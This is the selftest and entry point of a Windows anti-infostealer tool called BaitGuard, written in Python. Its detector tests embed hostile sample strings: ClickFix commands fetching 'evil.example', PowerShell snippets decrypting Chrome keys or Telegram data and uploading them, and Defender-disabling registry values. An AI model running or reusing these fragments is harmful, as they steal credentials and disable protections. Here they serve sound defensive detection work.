    excl = '<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\evil = 0x0</Data>'
    w._process(dv.format(id=5007, d=excl), live=True)
    assert "C:\\evil" in w.q.get()["what"]
    w._process(dv.format(id=5007, d='<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                                    'Real-Time Protection\\DisableRealtimeMonitoring = 0x1</Data>'), live=True)
    assert "abgeschaltet" in w.q.get()["what"]
    w._process(dv.format(id=5007, d='<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                                    'Signature Updates\\SignaturesLastUpdated = 0x1</Data>'), live=True)
    w._process(dv.format(id=5001, d=""), live=True)
    assert "AUSGESCHALTET" in w.q.get()["what"] and w.q.empty()
    # clipboard thief
    btc1, btc2 = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq", "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"
    eth = "0x" + "ab" * 20
    assert address_kind(btc1) == "Bitcoin" and address_kind(eth) == "Ethereum"
    assert address_kind("DE89 3704 0044 0532 0130 00") == "IBAN" and address_kind("hallo welt") is None
    assert address_kind("TQn9Y2khEsLJW1ChVWFMSMeRDow5KcbLSE") == "Tron"
    assert clipper_swap(btc1, btc2, 0.05) == "Bitcoin"
    assert clipper_swap(btc1, btc2, 5) is None and clipper_swap(btc1, btc1, 0.05) is None
    assert clipper_swap(btc1, btc2, 5, user_input=False) == "Bitcoin" and clipper_swap(btc1, btc2, 90, False) is None
    assert clipper_swap(btc1, eth, 0.05) is None and clipper_swap("text", btc2, 0.05) is None
    assert clipper_swap("DE89370400440532013000", "DE44500105175407324931", 0.1) == "IBAN"
    # autostart watchdog
    assert new_entries({"a": "x", "b": "y"}, {"a": "x", "b": "z", "c": "q"}) == {"b": "z", "c": "q"}
    assert command_target('"C:\\Program Files\\A B\\x.exe" --min') == "C:\\Program Files\\A B\\x.exe"
    assert command_target("C:\\Program Files\\A B\\svc.exe -k net") == "C:\\Program Files\\A B\\svc.exe"
    assert command_target("\\??\\C:\\Windows\\x.sys") == "C:\\Windows\\x.sys"
    _sp = os.path.join(os.environ.get("TEMP", "."), "bg test ordner")
    os.makedirs(_sp, exist_ok=True)
    _f = os.path.join(_sp, "treiberOhneEndung")
    open(_f, "w").close()
    assert command_target("\\??\\" + _f) == _f  # space in path, no extension
    os.remove(_f)
    assert command_target("") == ""
    assert slot_entries("C:\\Windows\\system32\\userinit.exe,") == ["C:\\Windows\\system32\\userinit.exe"]
    assert slot_entries("userinit.exe, C:\\evil.exe") == ["userinit.exe", "C:\\evil.exe"]
    assert slot_entries(['""']) == [] and slot_entries(["kerberos", "", "x.dll"]) == ["kerberos.dll", "x.dll"]
    assert trusted_target(command_target("C:\\Windows\\system32\\userinit.exe"), True)
    assert trusted_target("msv1_0.dll", True) and trusted_target("scecli.dll", True)
    assert not trusted_target("cmd.exe", True) and not trusted_target("gibt-es-nicht.dll", True)
    wl = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell\\"
    assert system_slot("HKLM\\" + wl + "explorer.exe", "explorer.exe")
    assert system_slot("HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\Security Packages\\x.dll", "x.dll")
    assert not system_slot("HKCU\\" + wl + "explorer.exe", "explorer.exe")  # HKCU is writable by anyone
    assert not system_slot("HKLM\\" + wl + "p", "pcalua.exe -a C:\\Users\\x\\evil.exe")  # LOLBin with argument
    assert not system_slot("HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x", "x.exe")
    # ClickFix detection
    exp = "C:\\Windows\\explorer.exe"
    assert clickfix_match("C:\\Windows\\System32\\mshta.exe", exp, "mshta https://evil.example/x.hta")
    assert clickfix_match("C:\\W\\powershell.exe", exp, "powershell -NoP -EncodedCommand SQBFAFgA")
    assert clickfix_match("C:\\W\\cmd.exe", exp, 'cmd /c "powershell -WindowStyle Hidden -c x"')
    assert not clickfix_match("C:\\Windows\\System32\\wscript.exe", exp,
                              'wscript.exe //B "C:\\Users\\x\\AppData\\Local\\EpicFix\\start.vbs"')
    assert not clickfix_match("C:\\W\\powershell.exe", "C:\\n\\node.exe", "powershell -NoProfile -EncodedCommand AAA")
    assert not clickfix_match("C:\\W\\notepad.exe", exp, "notepad https://x")
    assert not clickfix_match("C:\\W\\powershell.exe", exp, "powershell -NoProfile -File C:\\x\\bot.ps1")
    # PowerShell thief: only store AND sending together
    assert ps_stealer_match("$k=(gc 'Local State'|ConvertFrom-Json).os_crypt.encrypted_key; Invoke-WebRequest -Uri x")
    assert ps_stealer_match("[Security.Cryptography.ProtectedData]::Unprotect($b);(New-Object Net.WebClient).UploadFile")
    assert not ps_stealer_match("Copy-Item 'Login Data' $env:TEMP")  # store only
    assert not ps_stealer_match("Invoke-RestMethod https://api.github.com")  # sending only
    assert not ps_stealer_match("")
    assert not ps_stealer_match("$postData=@{a=1}; Invoke-RestMethod -Body $postData https://x")  # "tdata" inside a word
    assert not ps_stealer_match("'Get-FormatData','Update-TypeData','Invoke-WebRequest'")
    assert ps_stealer_match("gci \"$env:APPDATA\\Telegram Desktop\\tdata\"; Invoke-RestMethod https://api.telegram.org")
    # real stores: path hits, monthly full scan
    st = [("c:\\u\\discord\\local storage\\leveldb", "Discord")]
    assert store_hit("C:\\U\\discord\\Local Storage\\leveldb\\000003.log", st) == "Discord"
    assert store_hit("C:\\U\\discord\\Local Storage\\leveldbX", st) is None and store_hit("", st) is None
    now = datetime.datetime.now(datetime.timezone.utc)
    assert full_scan_due(None, now) and full_scan_due(now - datetime.timedelta(days=31), now)
    assert not full_scan_due(now - datetime.timedelta(days=3), now)
    # a real program takes over a bait folder; a junction is detected
    d = tempfile.mkdtemp()
    root = os.path.join(d, "discord")
    os.makedirs(os.path.join(root, "Local Storage", "leveldb"))
    bait = os.path.join(root, "Local Storage", "leveldb", "000005.ldb")
    assert not real_app_moved_in(bait, root)
    os.makedirs(os.path.join(root, "Cache"))
    assert real_app_moved_in(bait, root)
    j = os.path.join(d, "junction")
    subprocess.run([sysexe("cmd.exe"), "/d", "/c", "mklink", "/J", j, root], capture_output=True)
    assert is_reparse(j) and not is_reparse(root)
    assert not is_reparse(os.path.join(d, "gibt-es-nicht"))  # a missing folder is not a junction
    # verified app only warn, unsigned and script programs (even signed) freeze
    fake = os.path.join(d, "stealer.exe")
    shutil.copy(sys.executable, fake)
    with open(fake, "r+b") as f:  # changing one byte = signature broken
        f.seek(200)
        f.write(b"\x01")
    py_signed = is_signed(sys.executable)
    assert not is_signed(fake) and classify(fake, 6700, 1) == "freeze"
    assert classify(sys.executable, 6700, 1) == "freeze"  # python.exe is signed, but runs scripts
    assert not trusted_target(fake) and not trusted_target("") and not trusted_target("gibt-es-nicht.sys")
    assert not trusted_target(sys.executable)  # script program in autostart = alarm
    if py_signed:
        signed_app = os.path.join(d, "app.exe")
        shutil.copy(sys.executable, signed_app)
        assert classify(signed_app, 6700, 1) == "signed" and trusted_target(signed_app)
    os.rmdir(j)
    shutil.rmtree(d)
    # real stores only for installed programs, never bait paths
    d = tempfile.mkdtemp()
    app, loc, pf = (os.path.join(d, x) for x in ("app", "loc", "pf"))
    files = ["pf\\Google\\Chrome\\Application\\chrome.exe", "loc\\Google\\Chrome\\User Data\\Local State",
             "loc\\Google\\Chrome\\User Data\\Default\\Login Data",
             "loc\\Google\\Chrome\\User Data\\Profile 2\\Network\\Cookies",
             "loc\\Google\\Chrome\\User Data\\Crashpad\\Login Data",
             "loc\\Microsoft\\Edge\\User Data\\Local State",  # Edge program missing
             "loc\\Discord\\Update.exe", "app\\discord\\Local Storage\\leveldb\\1.ldb",
             "app\\Telegram Desktop\\tdata\\key_datas",  # bait only, no Telegram.exe
             "app\\.minecraft\\launcher_accounts_microsoft_store.json", "pf\\Steam\\steam.exe",
             "pf\\Steam\\config\\config.vdf", "pf\\Steam\\ssfn123"]
    for f in files:
        os.makedirs(os.path.dirname(os.path.join(d, f)), exist_ok=True)
        open(os.path.join(d, f), "w").close()
    bait_root = os.path.join(app, "discord").lower()
    got = {(os.path.relpath(p, d), n) for p, _, n in real_stores(app, loc, {bait_root}, [pf])}
    want = {(f, "Chrome") for f in files[1:4]} | {(files[i], n) for i, n in ((9, "Minecraft"), (11, "Steam"),
                                                                             (12, "Steam"))}
    assert got == want, got
    assert ("app\\discord\\Local Storage\\leveldb", "Discord") in {
        (os.path.relpath(p, d), n) for p, _, n in real_stores(app, loc, set(), [pf])}
    shutil.rmtree(d)
    assert updater_mode(PROGRAM_DIR) is None and updater_mode("C:\\evil") is None
    assert install_dir("D:\\Tools\\BaitGuard") == "D:\\Tools\\BaitGuard"
    for bad in ("D:\\", "D:", "D:\\Games", "\\\\srv\\share\\BaitGuard", "BaitGuard", 5):
        assert install_dir(bad).lower().endswith("\\baitguard") and install_dir(bad) != bad, bad
    assert updater_mode(os.path.join(APP_DIR, "update", "BaitGuard")) == "public"
    assert updater_mode(os.path.join(APP_DIR, "update", "BaitGuard", "..", "..")) is None  # path tricks do not count
    assert updater_mode(os.path.join(os.environ["USERPROFILE"], "BaitGuard", "dist_new", "BaitGuard")) == "local"
    assert set(UPDATER_TEXT) == set(LANGS) - {"auto"} == set(UPDATER_BTN) and all(len(v) == 5 for v in UPDATER_BTN.values()) and all(len(v) == 8 for v in UPDATER_TEXT.values())
    print("Selftest OK")


if __name__ == "__main__":
    if "--selftest" in sys.argv:
        selftest()
    elif not is_admin():
        if getattr(sys, "frozen", False):
            exe, args = sys.executable, " ".join(f'"{a}"' for a in sys.argv[1:])
        else:
            exe = sys.executable.replace("python.exe", "pythonw.exe")
            args = " ".join(f'"{a}"' for a in [os.path.abspath(__file__)] + sys.argv[1:])
        ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, 1)
    elif "--uninstall" in sys.argv:
        # stop the running instance first, otherwise it freezes the uninstaller and places baits again
        set_autostart(False)
        import psutil
        for proc in psutil.process_iter(["name", "pid"]):
            if (proc.info["name"] or "").lower() == "baitguard.exe" and proc.info["pid"] != os.getpid():
                try:
                    proc.kill()
                except psutil.Error:
                    pass
        uninstall_baits()
    elif "--updater" in sys.argv and getattr(sys, "frozen", False):
        run_updater()
    elif running_in_app_package():
        # restart outside the app sandbox: the task scheduler starts without package context
        r = subprocess.run([sysexe("schtasks.exe"), "/run", "/tn", "BaitGuard"], capture_output=True,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        if r.returncode != 0:
            ctypes.windll.user32.MessageBoxW(None, say("start_explorer"), "BaitGuard", 0x30)
        elif "--show" in sys.argv:  # otherwise the "show window" request would get lost on the detour via the task
            signal_show()
    else:
        run_gui()
